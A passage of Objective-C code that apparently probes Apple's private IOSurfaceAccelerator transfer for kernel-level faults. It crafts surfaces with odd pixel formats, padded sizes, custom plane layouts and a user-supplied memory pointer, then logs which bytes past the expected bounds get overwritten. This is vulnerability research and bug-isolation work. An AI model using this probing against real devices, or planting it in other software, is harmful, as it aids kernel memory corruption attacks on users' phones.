                   self.mode == KPRebootIsolationModeAutoA420 ||
                   self.mode == KPRebootIsolationModeAutoW10 ||
                   self.mode == KPRebootIsolationModeAutoX420 ||
                   self.mode == KPRebootIsolationModeAutoX420Geom ||
                   self.mode == KPRebootIsolationModeAutoX420_64 ||
                   self.mode == KPRebootIsolationModeAutoX420Pad ||
                   self.mode == KPRebootIsolationModeAutoX420_256Pad ||
                   self.mode == KPRebootIsolationModeAutoX420UserPtr ||
                   self.mode == KPRebootIsolationModeAutoX420_96Pad ||
                   self.mode == KPRebootIsolationModeAutoX420Tail ||
                   self.mode == KPRebootIsolationModeAutoX420Layout ||
                   self.mode == KPRebootIsolationModeAutoX420_384Pad ||
                   self.mode == KPRebootIsolationModeAutoX420_512Pad ||
                   self.mode == KPRebootIsolationModeAutoX420_192Pad) {
            uint32_t af = '&420';
            if (self.mode == KPRebootIsolationModeAuto422) af = '&422';
            else if (self.mode == KPRebootIsolationModeAutoA420) af = 'a420';
            else if (self.mode == KPRebootIsolationModeAutoW10) af = '&w10';
            else if (self.mode == KPRebootIsolationModeAutoX420 ||
                     self.mode == KPRebootIsolationModeAutoX420Geom ||
                     self.mode == KPRebootIsolationModeAutoX420_64 ||
                     self.mode == KPRebootIsolationModeAutoX420Pad ||
                     self.mode == KPRebootIsolationModeAutoX420_256Pad ||
                     self.mode == KPRebootIsolationModeAutoX420UserPtr ||
                     self.mode == KPRebootIsolationModeAutoX420_96Pad ||
                     self.mode == KPRebootIsolationModeAutoX420Tail ||
                     self.mode == KPRebootIsolationModeAutoX420Layout ||
                     self.mode == KPRebootIsolationModeAutoX420_384Pad ||
                     self.mode == KPRebootIsolationModeAutoX420_512Pad ||
                     self.mode == KPRebootIsolationModeAutoX420_192Pad) af = 'x420';
            NSInteger dim = 128;
            if (self.mode == KPRebootIsolationModeAutoX420_64) dim = 64;
            else if (self.mode == KPRebootIsolationModeAutoX420_96Pad) dim = 96;
            else if (self.mode == KPRebootIsolationModeAutoX420_192Pad) dim = 192;
            else if (self.mode == KPRebootIsolationModeAutoX420_256Pad) dim = 256;
            else if (self.mode == KPRebootIsolationModeAutoX420_384Pad) dim = 384;
            else if (self.mode == KPRebootIsolationModeAutoX420_512Pad) dim = 512;
            BOOL skipTransfer = (self.mode == KPRebootIsolationModeAutoX420Geom);
            const char *suffix = "";
            if (self.mode == KPRebootIsolationModeAutoX420Pad) suffix = "_pad";
            else if (self.mode == KPRebootIsolationModeAutoX420_256Pad) suffix = "_256pad";
            else if (self.mode == KPRebootIsolationModeAutoX420UserPtr) suffix = "_uptr";
            else if (self.mode == KPRebootIsolationModeAutoX420_96Pad) suffix = "_96pad";
            else if (self.mode == KPRebootIsolationModeAutoX420_192Pad) suffix = "_192pad";
            else if (self.mode == KPRebootIsolationModeAutoX420Tail) suffix = "_tail";
            else if (self.mode == KPRebootIsolationModeAutoX420Layout) suffix = "_layout";
            else if (self.mode == KPRebootIsolationModeAutoX420_384Pad) suffix = "_384pad";
            else if (self.mode == KPRebootIsolationModeAutoX420_512Pad) suffix = "_512pad";
            else if (skipTransfer) suffix = "_geom";
            if (self.mode == KPRebootIsolationModeAutoX420Layout && IOSurfaceLock(liveSurf, 0, NULL) == KERN_SUCCESS) {
                uint8_t *lb = (uint8_t *)IOSurfaceGetBaseAddress(liveSurf);
                if (lb) {
                    for (size_t py = 0; py < 64; py++) {
                        for (size_t px = 0; px < 64; px++) {
                            size_t off = (py * 64 + px) * 4;
                            lb[off + 0] = (uint8_t)((px * 4) & 0xff);
                            lb[off + 1] = (uint8_t)((py * 4) & 0xff);
                            lb[off + 2] = (uint8_t)(((px + py) * 2) & 0xff);
                            lb[off + 3] = 0xff;
                        }
                    }
                }
                IOSurfaceUnlock(liveSurf, 0, NULL);
            }
            NSString *fmtName = [NSString stringWithFormat:@"%c%c%c%c_%ld%s",
                                 (char)(af >> 24), (char)(af >> 16), (char)(af >> 8), (char)af,
                                 (long)dim, suffix];
            [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:autoTile:%@:create", fmtName]];
            NSMutableDictionary *afProps = [NSMutableDictionary dictionaryWithDictionary:@{
                (__bridge NSString *)kIOSurfaceWidth: @(dim),
                (__bridge NSString *)kIOSurfaceHeight: @(dim),
                (__bridge NSString *)kIOSurfacePixelFormat: @(af)
            }];
            vm_address_t userPtrBuf = 0;
            size_t userPtrSz = 131072;
            if (self.mode == KPRebootIsolationModeAutoX420Pad ||
                self.mode == KPRebootIsolationModeAutoX420Tail ||
                self.mode == KPRebootIsolationModeAutoX420Layout ||
                self.mode == KPRebootIsolationModeAutoX420_192Pad) {
                afProps[(__bridge NSString *)kIOSurfaceAllocSize] = @(131072);
            } else if (self.mode == KPRebootIsolationModeAutoX420_96Pad) {
                afProps[(__bridge NSString *)kIOSurfaceAllocSize] = @(65536);
            } else if (self.mode == KPRebootIsolationModeAutoX420_256Pad) {
                afProps[(__bridge NSString *)kIOSurfaceAllocSize] = @(262144);
            } else if (self.mode == KPRebootIsolationModeAutoX420_384Pad ||
                       self.mode == KPRebootIsolationModeAutoX420_512Pad) {
                afProps[(__bridge NSString *)kIOSurfaceAllocSize] = @(524288);
            } else if (self.mode == KPRebootIsolationModeAutoX420UserPtr) {
                if (vm_allocate(mach_task_self(), &userPtrBuf, userPtrSz, VM_FLAGS_ANYWHERE) == KERN_SUCCESS && userPtrBuf) {
                    memset((void *)userPtrBuf, 0x11, userPtrSz);
                    afProps[@"IOSurfaceAddress"] = @((uint64_t)userPtrBuf);
                    afProps[(__bridge NSString *)kIOSurfaceAllocSize] = @(userPtrSz);
                }
            }
            IOSurfaceRef afSurf = IOSurfaceCreate((__bridge CFDictionaryRef)afProps);
            NSString *aLine = nil;
            if (afSurf) {
                size_t afSz = IOSurfaceGetAllocSize(afSurf);
                size_t afPl = IOSurfaceGetPlaneCount(afSurf);
                NSMutableArray<NSString *> *plDesc = [NSMutableArray array];
                uintptr_t basePtr = 0;
                if (IOSurfaceLock(afSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                    basePtr = (uintptr_t)IOSurfaceGetBaseAddress(afSurf);
                    for (size_t pi = 0; pi < afPl; pi++) {
                        size_t pw = IOSurfaceGetWidthOfPlane(afSurf, pi);
                        size_t ph = IOSurfaceGetHeightOfPlane(afSurf, pi);
                        size_t pbpr = IOSurfaceGetBytesPerRowOfPlane(afSurf, pi);
                        uintptr_t pBase = (uintptr_t)IOSurfaceGetBaseAddressOfPlane(afSurf, pi);
                        long long pOff = (basePtr && pBase >= basePtr) ? (long long)(pBase - basePtr) : -1;
                        [plDesc addObject:[NSString stringWithFormat:@"p%zu(%zux%zu,bpr=%zu,off=%lld)",
                                           pi, pw, ph, pbpr, pOff]];
                    }
                    IOSurfaceUnlock(afSurf, kIOSurfaceLockReadOnly, NULL);
                }
                CFDictionaryRef allVals = IOSurfaceCopyAllValues(afSurf);
                NSString *valsDesc = allVals ? [NSString stringWithFormat:@"%@", (__bridge NSDictionary *)allVals] : @"nil";
                if (allVals) CFRelease(allVals);
                valsDesc = [[valsDesc stringByReplacingOccurrencesOfString:@"\n" withString:@" "]
                            stringByReplacingOccurrencesOfString:@"    " withString:@" "];
                size_t maxValsLen = skipTransfer ? 1400 : 360;
                if (valsDesc.length > maxValsLen) valsDesc = [valsDesc substringToIndex:maxValsLen];
                NSString *preGeom = [NSString stringWithFormat:@"  iosa:autoTile:%@ preTransfer sz=%zu pl=%zu planes=[%@] vals=%@",
                                     fmtName, afSz, afPl, [plDesc componentsJoinedByString:@","], valsDesc];
                [KPLog.shared append:preGeom];
                [report appendFormat:@"%@\n", preGeom];

                if (skipTransfer) {
                    aLine = [NSString stringWithFormat:@"  iosa:autoTile:%@ -> GEOM_ONLY(sz=%zu,pl=%zu)",
                             fmtName, afSz, afPl];
                } else {
                    if (IOSurfaceLock(afSurf, 0, NULL) == KERN_SUCCESS) {
                        void *ab = IOSurfaceGetBaseAddress(afSurf);
                        if (ab && afSz > 0) memset(ab, 0x11, afSz);
                        IOSurfaceUnlock(afSurf, 0, NULL);
                    }
                    [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:autoTile:%@:transfer", fmtName]];
                    kern_return_t afKr = (kern_return_t)0xe00002c7;
                    @try { afKr = fTransfer(accel, liveSurf, afSurf, NULL, NULL, NULL, NULL); }
                    @catch (NSException *ex) { (void)ex; afKr = (kern_return_t)0xe00002bc; }
                    uint8_t afB0 = 0, afBEnd = 0;
                    ssize_t firstDiff = -1, lastDiff = -1;
                    size_t diffCnt = 0;
                    NSMutableArray<NSString *> *pgSpans = [NSMutableArray array];
                    if (IOSurfaceLock(afSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *ab = (const uint8_t *)IOSurfaceGetBaseAddress(afSurf);
                        if (ab && afSz > 0) {
                            afB0 = ab[0];
                            afBEnd = ab[afSz - 1];
                            size_t numPages = (afSz + 16383) / 16384;
                            for (size_t pg = 0; pg < numPages && pg < 64; pg++) {
                                size_t pStart = pg * 16384;
                                size_t pEnd = (pStart + 16384 <= afSz) ? (pStart + 16384) : afSz;
                                size_t pDiff = 0;
                                for (size_t idx = pStart; idx < pEnd; idx++) {
                                    if (ab[idx] != 0x11) {
                                        if (firstDiff < 0) firstDiff = (ssize_t)idx;
                                        lastDiff = (ssize_t)idx;
                                        diffCnt++;
                                        pDiff++;
                                    }
                                }
                                if (pDiff > 0) {
                                    [pgSpans addObject:[NSString stringWithFormat:@"p%zu=%zu", pg, pDiff]];
                                }
                            }
                        }
                        IOSurfaceUnlock(afSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    aLine = [NSString stringWithFormat:@"  iosa:autoTile:%@ -> sz=%zu pl=%zu kr=0x%x b0=0x%02x bEnd=0x%02x span=(%zd..%zd,cnt=%zu,pages=[%@])",
                             fmtName, afSz, afPl, (unsigned)afKr, afB0, afBEnd, firstDiff, lastDiff, diffCnt,
                             [pgSpans componentsJoinedByString:@","]];
                    if (self.mode == KPRebootIsolationModeAutoX420Tail) {
                        NSMutableString *tailHex = [NSMutableString string];
                        if (IOSurfaceLock(afSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                            const uint8_t *ab = (const uint8_t *)IOSurfaceGetBaseAddress(afSurf);
                            if (ab && afSz >= 16512) {
                                for (size_t ti = 16384; ti < 16512 && ti < afSz; ti++) {
                                    [tailHex appendFormat:@"%02x", ab[ti]];
                                }
                            }
                            IOSurfaceUnlock(afSurf, kIOSurfaceLockReadOnly, NULL);
                        }
                        kern_return_t revKr = (kern_return_t)0xe00002c7;
                        uint8_t revB0 = 0;
                        IOSurfaceRef revDst = IOSurfaceCreate((__bridge CFDictionaryRef)@{
                            (__bridge NSString *)kIOSurfaceWidth: @128,
                            (__bridge NSString *)kIOSurfaceHeight: @128,
                            (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
                            (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
                        });
                        if (revDst) {
                            @try { revKr = fTransfer(accel, afSurf, revDst, NULL, NULL, NULL, NULL); }
                            @catch (NSException *ex) { (void)ex; revKr = (kern_return_t)0xe00002bc; }
                            if (IOSurfaceLock(revDst, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                                const uint8_t *rb = (const uint8_t *)IOSurfaceGetBaseAddress(revDst);
                                if (rb) revB0 = rb[0];
                                IOSurfaceUnlock(revDst, kIOSurfaceLockReadOnly, NULL);
                            }
                            CFRelease(revDst);
                        }
                        NSString *tLine = [NSString stringWithFormat:@"  iosa:tail128 rev=(kr=0x%x,b0=0x%02x) p1[0..127]=%@",
                                           (unsigned)revKr, revB0, tailHex];
                        [KPLog.shared append:tLine];
                        [report appendFormat:@"%@\n", tLine];
                    }
                    if (self.mode == KPRebootIsolationModeAutoX420Layout) {
                        NSMutableArray<NSString *> *runs = [NSMutableArray array];
                        NSMutableString *hdrHex = [NSMutableString string];
                        NSMutableString *midHex = [NSMutableString string];
                        NSMutableString *edgeHex = [NSMutableString string];
                        if (IOSurfaceLock(afSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                            const uint8_t *ab = (const uint8_t *)IOSurfaceGetBaseAddress(afSurf);
                            if (ab && afSz >= 16512) {
                                size_t runStart = SIZE_MAX;
                                for (size_t idx = 0; idx < afSz; idx++) {
                                    BOOL mod = (ab[idx] != 0x11);
                                    if (mod && runStart == SIZE_MAX) runStart = idx;
                                    else if (!mod && runStart != SIZE_MAX) {
                                        if (runs.count < 16) [runs addObject:[NSString stringWithFormat:@"%zu..%zu(%zu)", runStart, idx - 1, idx - runStart]];
                                        runStart = SIZE_MAX;
                                    }
                                }
                                if (runStart != SIZE_MAX && runs.count < 16) {
                                    [runs addObject:[NSString stringWithFormat:@"%zu..%zu(%zu)", runStart, afSz - 1, afSz - runStart]];
                                }
                                for (size_t i = 0; i < 32; i++) [hdrHex appendFormat:@"%02x", ab[i]];
                                for (size_t i = 8192; i < 8224; i++) [midHex appendFormat:@"%02x", ab[i]];
                                for (size_t i = 16352; i < 16416; i++) [edgeHex appendFormat:@"%02x", ab[i]];
                            }
                            IOSurfaceUnlock(afSurf, kIOSurfaceLockReadOnly, NULL);
                        }
                        NSDictionary *piProps = @{
                            (__bridge NSString *)kIOSurfaceWidth: @128,
                            (__bridge NSString *)kIOSurfaceHeight: @128,
                            (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                            (__bridge NSString *)kIOSurfacePlaneInfo: @[
                                @{ (__bridge NSString *)kIOSurfacePlaneWidth: @128, (__bridge NSString *)kIOSurfacePlaneHeight: @128, (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @128, (__bridge NSString *)kIOSurfacePlaneOffset: @0, (__bridge NSString *)kIOSurfacePlaneSize: @16384 },
                                @{ (__bridge NSString *)kIOSurfacePlaneWidth: @64, (__bridge NSString *)kIOSurfacePlaneHeight: @64, (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @128, (__bridge NSString *)kIOSurfacePlaneOffset: @16384, (__bridge NSString *)kIOSurfacePlaneSize: @8192 }
                            ]
                        };
                        IOSurfaceRef piSurf = IOSurfaceCreate((__bridge CFDictionaryRef)piProps);
                        size_t piSz = piSurf ? IOSurfaceGetAllocSize(piSurf) : 0;
                        size_t piPl = piSurf ? IOSurfaceGetPlaneCount(piSurf) : 0;
                        kern_return_t piKr = (kern_return_t)0xe00002c7;
                        if (piSurf) {
                            @try { piKr = fTransfer(accel, liveSurf, piSurf, NULL, NULL, NULL, NULL); }
                            @catch (NSException *ex) { (void)ex; piKr = (kern_return_t)0xe00002bc; }
                            CFRelease(piSurf);
                        }
                        NSString *lLine = [NSString stringWithFormat:@"  iosa:layout128 runs=[%@] @0=%@ @8k=%@ @16352..16415=%@ pi=(ok=%d,sz=%zu,pl=%zu,kr=0x%x)",
                                           [runs componentsJoinedByString:@","], hdrHex, midHex, edgeHex,
                                           piSurf != NULL, piSz, piPl, (unsigned)piKr];
                        [KPLog.shared append:lLine];
                        [report appendFormat:@"%@\n", lLine];
                    }
                }
                CFRelease(afSurf);
            } else {
                aLine = [NSString stringWithFormat:@"  iosa:autoTile:%@ -> nil", fmtName];
            }
            if (userPtrBuf) vm_deallocate(mach_task_self(), userPtrBuf, userPtrSz);
            [KPLog.shared append:aLine];
            [report appendFormat:@"%@\n", aLine];
        } else if (self.mode == KPRebootIsolationModePosY) {
            IOSurfaceRef tileDst = IOSurfaceCreate((__bridge CFDictionaryRef)bgra64Props);
            if (tileDst) {
                [KPLog.shared setBreadcrumb:@"iosa:posY"];
                CFStringRef *srPtr = (CFStringRef *)dlsym(isaFw, "kIOSurfaceAcceleratorSourceRect");
                CFStringRef *drPtr = (CFStringRef *)dlsym(isaFw, "kIOSurfaceAcceleratorDestRect");
                NSString *srK = (srPtr && *srPtr) ? (__bridge NSString *)(*srPtr) : @"SourceRect";
                NSString *drK = (drPtr && *drPtr) ? (__bridge NSString *)(*drPtr) : @"DestRect";
                NSDictionary *posYOpts = @{
                    srK: @{ @"X": @0, @"Y": @16, @"Width": @64, @"Height": @64 },
                    drK: @{ @"X": @0, @"Y": @16, @"Width": @64, @"Height": @64 }
                };
                kern_return_t posYKr = (kern_return_t)0xe00002c7;
                @try { posYKr = fTransfer(accel, liveSurf, tileDst, (__bridge CFDictionaryRef)posYOpts, NULL, NULL, NULL); }
                @catch (NSException *ex) { (void)ex; posYKr = (kern_return_t)0xe00002bc; }
                NSString *pLine = [NSString stringWithFormat:@"  iosa:posY -> kr=0x%x", (unsigned)posYKr];
                [KPLog.shared append:pLine];
                [report appendFormat:@"%@\n", pLine];
                CFRelease(tileDst);
            }
        } else if (self.mode == KPRebootIsolationModeAutoX420Rect) {
            struct { NSInteger w; NSInteger h; } rectDims[2] = { { 128, 64 }, { 64, 128 } };
            for (size_t ri = 0; ri < 2; ri++) {
                NSInteger rw = rectDims[ri].w, rh = rectDims[ri].h;
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:rect:%ldx%ld", (long)rw, (long)rh]];
                NSDictionary *rProps = @{
                    (__bridge NSString *)kIOSurfaceWidth: @(rw),
                    (__bridge NSString *)kIOSurfaceHeight: @(rh),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @131072
                };
                IOSurfaceRef rSurf = IOSurfaceCreate((__bridge CFDictionaryRef)rProps);
                NSString *rLine = nil;
                if (rSurf) {
                    size_t rSz = IOSurfaceGetAllocSize(rSurf);
                    size_t rPl = IOSurfaceGetPlaneCount(rSurf);
                    if (IOSurfaceLock(rSurf, 0, NULL) == KERN_SUCCESS) {
                        void *rb = IOSurfaceGetBaseAddress(rSurf);
                        if (rb && rSz > 0) memset(rb, 0x11, rSz);
                        IOSurfaceUnlock(rSurf, 0, NULL);
                    }
                    kern_return_t rKr = (kern_return_t)0xe00002c7;
                    @try { rKr = fTransfer(accel, liveSurf, rSurf, NULL, NULL, NULL, NULL); }
                    @catch (NSException *ex) { (void)ex; rKr = (kern_return_t)0xe00002bc; }
                    ssize_t fDiff = -1, lDiff = -1;
                    size_t dCnt = 0;
                    if (IOSurfaceLock(rSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *rb = (const uint8_t *)IOSurfaceGetBaseAddress(rSurf);
                        if (rb && rSz > 0) {
                            for (size_t idx = 0; idx < rSz; idx++) {
                                if (rb[idx] != 0x11) {
                                    if (fDiff < 0) fDiff = (ssize_t)idx;
                                    lDiff = (ssize_t)idx;
                                    dCnt++;
                                }
                            }
                        }
                        IOSurfaceUnlock(rSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    rLine = [NSString stringWithFormat:@"  iosa:rect(%ldx%ld) -> sz=%zu pl=%zu kr=0x%x span=(%zd..%zd,cnt=%zu)",
                             (long)rw, (long)rh, rSz, rPl, (unsigned)rKr, fDiff, lDiff, dCnt];
                    CFRelease(rSurf);
                } else {
                    rLine = [NSString stringWithFormat:@"  iosa:rect(%ldx%ld) -> nil", (long)rw, (long)rh];
                }
                [KPLog.shared append:rLine];
                [report appendFormat:@"%@\n", rLine];
            }
        } else if (self.mode == KPRebootIsolationModeAutoX420PlaneInfo) {
            [KPLog.shared setBreadcrumb:@"iosa:planeInfo128"];
            NSDictionary *piProps = @{
                (__bridge NSString *)kIOSurfaceWidth: @128,
                (__bridge NSString *)kIOSurfaceHeight: @128,
                (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                (__bridge NSString *)kIOSurfacePlaneInfo: @[
                    @{ (__bridge NSString *)kIOSurfacePlaneWidth: @128, (__bridge NSString *)kIOSurfacePlaneHeight: @128, (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @128, (__bridge NSString *)kIOSurfacePlaneOffset: @0, (__bridge NSString *)kIOSurfacePlaneSize: @16384 },
                    @{ (__bridge NSString *)kIOSurfacePlaneWidth: @64, (__bridge NSString *)kIOSurfacePlaneHeight: @64, (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @128, (__bridge NSString *)kIOSurfacePlaneOffset: @16384, (__bridge NSString *)kIOSurfacePlaneSize: @8192 }
                ]
            };
            IOSurfaceRef piSurf = IOSurfaceCreate((__bridge CFDictionaryRef)piProps);
            if (piSurf) {
                size_t piSz = IOSurfaceGetAllocSize(piSurf);
                size_t piPl = IOSurfaceGetPlaneCount(piSurf);
                if (IOSurfaceLock(piSurf, 0, NULL) == KERN_SUCCESS) {
                    void *pb = IOSurfaceGetBaseAddress(piSurf);
                    if (pb && piSz > 0) memset(pb, 0x11, piSz);
                    IOSurfaceUnlock(piSurf, 0, NULL);
                }
                kern_return_t piKr = (kern_return_t)0xe00002c7;
                @try { piKr = fTransfer(accel, liveSurf, piSurf, NULL, NULL, NULL, NULL); }
                @catch (NSException *ex) { (void)ex; piKr = (kern_return_t)0xe00002bc; }
                NSMutableArray<NSString *> *runs = [NSMutableArray array];
                NSMutableArray<NSString *> *plDesc = [NSMutableArray array];
                if (IOSurfaceLock(piSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                    const uint8_t *pb = (const uint8_t *)IOSurfaceGetBaseAddress(piSurf);
                    uintptr_t basePtr = (uintptr_t)pb;
                    for (size_t pi = 0; pi < piPl; pi++) {
                        uintptr_t pBase = (uintptr_t)IOSurfaceGetBaseAddressOfPlane(piSurf, pi);
                        long long pOff = (basePtr && pBase >= basePtr) ? (long long)(pBase - basePtr) : -1;
                        [plDesc addObject:[NSString stringWithFormat:@"p%zu(bpr=%zu,off=%lld)", pi, IOSurfaceGetBytesPerRowOfPlane(piSurf, pi), pOff]];
                    }
                    if (pb && piSz > 0) {
                        size_t rStart = SIZE_MAX;
                        for (size_t idx = 0; idx < piSz; idx++) {
                            BOOL mod = (pb[idx] != 0x11);
                            if (mod && rStart == SIZE_MAX) rStart = idx;
                            else if (!mod && rStart != SIZE_MAX) {
                                if (runs.count < 16) [runs addObject:[NSString stringWithFormat:@"%zu..%zu(%zu)", rStart, idx - 1, idx - rStart]];
                                rStart = SIZE_MAX;
                            }
                        }
                        if (rStart != SIZE_MAX && runs.count < 16) {
                            [runs addObject:[NSString stringWithFormat:@"%zu..%zu(%zu)", rStart, piSz - 1, piSz - rStart]];
                        }
                    }
                    IOSurfaceUnlock(piSurf, kIOSurfaceLockReadOnly, NULL);
                }
                CFDictionaryRef piVals = IOSurfaceCopyAllValues(piSurf);
                NSString *valsStr = piVals ? [NSString stringWithFormat:@"%@", (__bridge NSDictionary *)piVals] : @"nil";
                if (piVals) CFRelease(piVals);
                valsStr = [[valsStr stringByReplacingOccurrencesOfString:@"\n" withString:@" "]
                           stringByReplacingOccurrencesOfString:@"    " withString:@" "];
                if (valsStr.length > 600) valsStr = [valsStr substringToIndex:600];
                NSString *piLine = [NSString stringWithFormat:@"  iosa:pi128 sz=%zu pl=%zu kr=0x%x planes=[%@] runs=[%@] vals=%@",
                                    piSz, piPl, (unsigned)piKr, [plDesc componentsJoinedByString:@","],
                                    [runs componentsJoinedByString:@","], valsStr];
                [KPLog.shared append:piLine];
                [report appendFormat:@"%@\n", piLine];
                CFRelease(piSurf);
            }
        } else if (self.mode == KPRebootIsolationModeAutoX420_192Tail) {
            struct { NSInteger dim; size_t allocSz; } sweep[2] = { { 192, 131072 }, { 320, 262144 } };
            for (size_t si = 0; si < 2; si++) {
                NSInteger sDim = sweep[si].dim;
                size_t sAlloc = sweep[si].allocSz;
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:tail:%ld", (long)sDim]];
                IOSurfaceRef sSurf = IOSurfaceCreate((__bridge CFDictionaryRef)@{
                    (__bridge NSString *)kIOSurfaceWidth: @(sDim),
                    (__bridge NSString *)kIOSurfaceHeight: @(sDim),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(sAlloc)
                });
                if (sSurf) {
                    size_t sSz = IOSurfaceGetAllocSize(sSurf);
                    if (IOSurfaceLock(sSurf, 0, NULL) == KERN_SUCCESS) {
                        void *sb = IOSurfaceGetBaseAddress(sSurf);
                        if (sb && sSz > 0) memset(sb, 0x11, sSz);
                        IOSurfaceUnlock(sSurf, 0, NULL);
                    }
                    kern_return_t sKr = (kern_return_t)0xe00002c7;
                    @try { sKr = fTransfer(accel, liveSurf, sSurf, NULL, NULL, NULL, NULL); }
                    @catch (NSException *ex) { (void)ex; sKr = (kern_return_t)0xe00002bc; }
                    NSMutableArray<NSString *> *runs = [NSMutableArray array];
                    NSMutableString *tailHex = [NSMutableString string];
                    if (IOSurfaceLock(sSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *sb = (const uint8_t *)IOSurfaceGetBaseAddress(sSurf);
                        if (sb && sSz > 0) {
                            size_t rStart = SIZE_MAX;
                            for (size_t idx = 0; idx < sSz; idx++) {
                                BOOL mod = (sb[idx] != 0x11);
                                if (mod && rStart == SIZE_MAX) rStart = idx;
                                else if (!mod && rStart != SIZE_MAX) {
                                    if (runs.count < 16) [runs addObject:[NSString stringWithFormat:@"%zu..%zu(%zu)", rStart, idx - 1, idx - rStart]];
                                    rStart = SIZE_MAX;
                                }
                            }
                            if (rStart != SIZE_MAX && runs.count < 16) {
                                [runs addObject:[NSString stringWithFormat:@"%zu..%zu(%zu)", rStart, sSz - 1, sSz - rStart]];
                            }
                            size_t tailOff = (sDim == 192) ? 49152 : 122880;
                            for (size_t ti = tailOff; ti < tailOff + 32 && ti < sSz; ti++) {
                                [tailHex appendFormat:@"%02x", sb[ti]];
                            }
                        }
                        IOSurfaceUnlock(sSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    NSString *sLine = [NSString stringWithFormat:@"  iosa:tail(%ld) sz=%zu kr=0x%x runs=[%@] tail32=%@",
                                       (long)sDim, sSz, (unsigned)sKr, [runs componentsJoinedByString:@","], tailHex];
                    [KPLog.shared append:sLine];
                    [report appendFormat:@"%@\n", sLine];
                    CFRelease(sSurf);
                }
            }
        } else if (self.mode == KPRebootIsolationModeAutoX420_256PlaneInfo) {
            [KPLog.shared setBreadcrumb:@"iosa:planeInfo256"];
            NSDictionary *pi256Props = @{
                (__bridge NSString *)kIOSurfaceWidth: @256,
                (__bridge NSString *)kIOSurfaceHeight: @256,
                (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                (__bridge NSString *)kIOSurfaceAllocSize: @131072,
                (__bridge NSString *)kIOSurfacePlaneInfo: @[
                    @{ (__bridge NSString *)kIOSurfacePlaneWidth: @256, (__bridge NSString *)kIOSurfacePlaneHeight: @256, (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @256, (__bridge NSString *)kIOSurfacePlaneOffset: @0, (__bridge NSString *)kIOSurfacePlaneSize: @65536 },
                    @{ (__bridge NSString *)kIOSurfacePlaneWidth: @128, (__bridge NSString *)kIOSurfacePlaneHeight: @128, (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @256, (__bridge NSString *)kIOSurfacePlaneOffset: @65536, (__bridge NSString *)kIOSurfacePlaneSize: @32768 }
                ]
            };
            IOSurfaceRef pi256 = IOSurfaceCreate((__bridge CFDictionaryRef)pi256Props);
            if (pi256) {
                size_t pSz = IOSurfaceGetAllocSize(pi256);
                size_t pPl = IOSurfaceGetPlaneCount(pi256);
                if (IOSurfaceLock(pi256, 0, NULL) == KERN_SUCCESS) {
                    void *pb = IOSurfaceGetBaseAddress(pi256);
                    if (pb && pSz > 0) memset(pb, 0x11, pSz);
                    IOSurfaceUnlock(pi256, 0, NULL);
                }
                kern_return_t pKr = (kern_return_t)0xe00002c7;
                @try { pKr = fTransfer(accel, liveSurf, pi256, NULL, NULL, NULL, NULL); }
                @catch (NSException *ex) { (void)ex; pKr = (kern_return_t)0xe00002bc; }
                NSMutableArray<NSString *> *runs = [NSMutableArray array];
                if (IOSurfaceLock(pi256, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                    const uint8_t *pb = (const uint8_t *)IOSurfaceGetBaseAddress(pi256);
                    if (pb && pSz > 0) {
                        size_t rStart = SIZE_MAX;
                        for (size_t idx = 0; idx < pSz; idx++) {
                            BOOL mod = (pb[idx] != 0x11);
                            if (mod && rStart == SIZE_MAX) rStart = idx;
                            else if (!mod && rStart != SIZE_MAX) {
                                if (runs.count < 16) [runs addObject:[NSString stringWithFormat:@"%zu..%zu(%zu)", rStart, idx - 1, idx - rStart]];
                                rStart = SIZE_MAX;
                            }
                        }
                        if (rStart != SIZE_MAX && runs.count < 16) {
                            [runs addObject:[NSString stringWithFormat:@"%zu..%zu(%zu)", rStart, pSz - 1, pSz - rStart]];
                        }
                    }
                    IOSurfaceUnlock(pi256, kIOSurfaceLockReadOnly, NULL);
                }
                NSString *pLine = [NSString stringWithFormat:@"  iosa:pi256 sz=%zu pl=%zu kr=0x%x runs=[%@]",
                                   pSz, pPl, (unsigned)pKr, [runs componentsJoinedByString:@","]];
                [KPLog.shared append:pLine];
                [report appendFormat:@"%@\n", pLine];
                CFRelease(pi256);
            }
        } else if (self.mode == KPRebootIsolationModeAutoX420_192_320PlaneInfo) {
            struct { NSInteger dim; size_t bpr; size_t p0Sz; size_t p1Sz; size_t allocSz; } piSweep[2] = {
                { 192, 256, 49152, 24576, 131072 },
                { 320, 384, 122880, 61440, 262144 }
            };
            for (size_t si = 0; si < 2; si++) {
                NSInteger sDim = piSweep[si].dim;
                size_t sBpr = piSweep[si].bpr, sP0 = piSweep[si].p0Sz, sP1 = piSweep[si].p1Sz, sAlloc = piSweep[si].allocSz;
